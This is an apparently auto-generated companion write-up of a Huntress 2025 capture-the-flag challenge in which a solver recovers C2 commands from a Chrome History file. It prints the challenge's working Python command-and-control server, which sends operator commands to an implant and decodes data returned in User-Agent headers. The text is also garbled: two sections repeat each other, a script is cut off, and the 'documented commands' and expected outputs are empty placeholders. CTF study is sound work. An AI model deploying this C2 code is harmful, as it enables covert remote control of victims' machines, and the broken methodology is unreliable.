# 01 XMDR

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F704568CAC6904A2`
> Repository: r34w0k3n/huntress2025
> Original path: Challenges/Day 19/01 - XMDR.md
> Source: https://github.com/r34w0k3n/huntress2025/blob/e8395f3ac8eff608ab82671ec61d68ab1e0e9867/Challenges/Day%2019/01%20-%20XMDR.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Huntress 2025
**Difficulty:** 

## Description

Category: Miscellaneous Author: John Hammond The challenge instance hosts a mock Managed Detection and Response interface. Investigating the Administrator's Downloads directory revealed an undetected file that was left behind: Upon clicking the Task button on the right, I was given the option to download the file: When we download this, it will be a password protected ZIP file containing the TAR/GZIP archive. Extracting it reveals a very basic C2 that utilizes Google Translate as a communication medium. There's no flag anywhere. The server.py file, however, revealed what the traffic might look like: At this point I had almost nothing and it was a shot in the dark that perhaps the Chrome History file might contain C2 commands. The History file is just an sqlite3 database, so I wrote a Python script to carve out relevant entries: !/usr/bin/env python3 import sqlite3 import re import urllib

## Concept

Category: Miscellaneous Author: John Hammond The challenge instance hosts a mock Managed Detection and Response interface. Investigating the Administrator's Downloads directory revealed an undetected file that was left behind: Upon clicking the Task button on the right, I was given the option to download the file: When we download this, it will be a password protected ZIP file containing the TAR/GZIP archive. Extracting it reveals a very basic C2 that utilizes Google Translate as a communication medium. There's no flag anywhere. The server.py file, however, revealed what the traffic might look like: At this point I had almost nothing and it was a shot in the dark that perhaps the Chrome History file might contain C2 commands. The History file is just an sqlite3 database, so I wrote a Python script to carve out relevant entries: !/usr/bin/env python3 import sqlite3 import re import urllib

## Objective

Reproduce the documented solution for 01 XMDR and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file, john, nslookup

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
#!/usr/bin/python

from uuid import uuid4
from urlparse import urlparse, parse_qs
from BaseHTTPServer import BaseHTTPRequestHandler,HTTPServer

serverPort = 80
secretkey = str(uuid4())

class webServer(BaseHTTPRequestHandler):

    def do_GET(self,):
        useragent = self.headers.get('User-Agent').split('|')
        querydata = parse_qs(urlparse(self.path).query)
        if 'key' in querydata:
            if querydata['key'][0] == secretkey:
                self.send_response(200)
                self.send_header("Content-type","text/html")
                self.end_headers()

                if len(useragent) == 2:
                    response = useragent[1].split(',')[0]
                    print(response.decode("base64"))
                    self.wfile.write("Not Found")
                    return
                cmd = raw_input("$ ")
                self.wfile.write("STARTCOMMAND{}ENDCOMMAND".format(cmd))
                return
        self.send_response(404)
        self.send_header("Content-type","text/html")
        self.end_headers()
        self.wfile.write("Not Found")
        return

    def log_message(self, format, *args):
        return

try:
    server = HTTPServer(("", serverPort), webServer)
    print("Server running on port: {}".format(serverPort))
    print("Secret Key: {}".format(secretkey))
    server.serve_forever()
except KeyboardInterrupt:
    server.socket.close()
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** The output from the above script looked like this:

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** I couldn't find anywhere in the C2 files where any kind of encoding besides base64 was occurring, so this was a bit confusing. A quick Google search revealed that I was looking at [uuencoding](https://en.wikipedia.org/wiki/Uuencoding). I made a minor adjustment to the above Python script to account for that and:

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
Flag: **<REDACTED_FLAG>**

---

**Files:**
- [extract.py](./files//01%20-%20XMDR/extract.py)
- [GTRS-1.zip](./files//01%20-%20XMDR/GTRS-1.zip)
- [History](./files//01%20-%20XMDR/History)
- [History.zip](./files//01%20-%20XMDR/History.zip)

## Source

- Repository: `r34w0k3n/huntress2025`
- Path: `Challenges/Day 19/01 - XMDR.md`
- Commit: `e8395f3ac8eff608ab82671ec61d68ab1e0e9867`
- URL: https://github.com/r34w0k3n/huntress2025/blob/e8395f3ac8eff608ab82671ec61d68ab1e0e9867/Challenges/Day%2019/01%20-%20XMDR.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
